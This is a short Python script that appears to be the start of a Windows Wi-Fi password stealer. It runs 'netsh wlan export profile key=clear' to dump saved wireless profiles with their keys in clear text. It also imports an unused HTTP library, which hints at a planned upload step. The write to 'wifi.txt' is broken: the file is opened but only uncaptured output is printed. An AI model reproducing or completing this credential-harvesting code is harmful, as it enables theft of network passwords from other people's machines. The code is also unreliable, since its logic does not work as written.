import os
import sys
import requests
import subprocess

path = os.getcwd()
li = os.listdir(path)
cmd = subprocess.run(['netsh','wlan','export','profile','key=clear']).stdout
with open('wifi.txt','w') as f:
    print(cmd)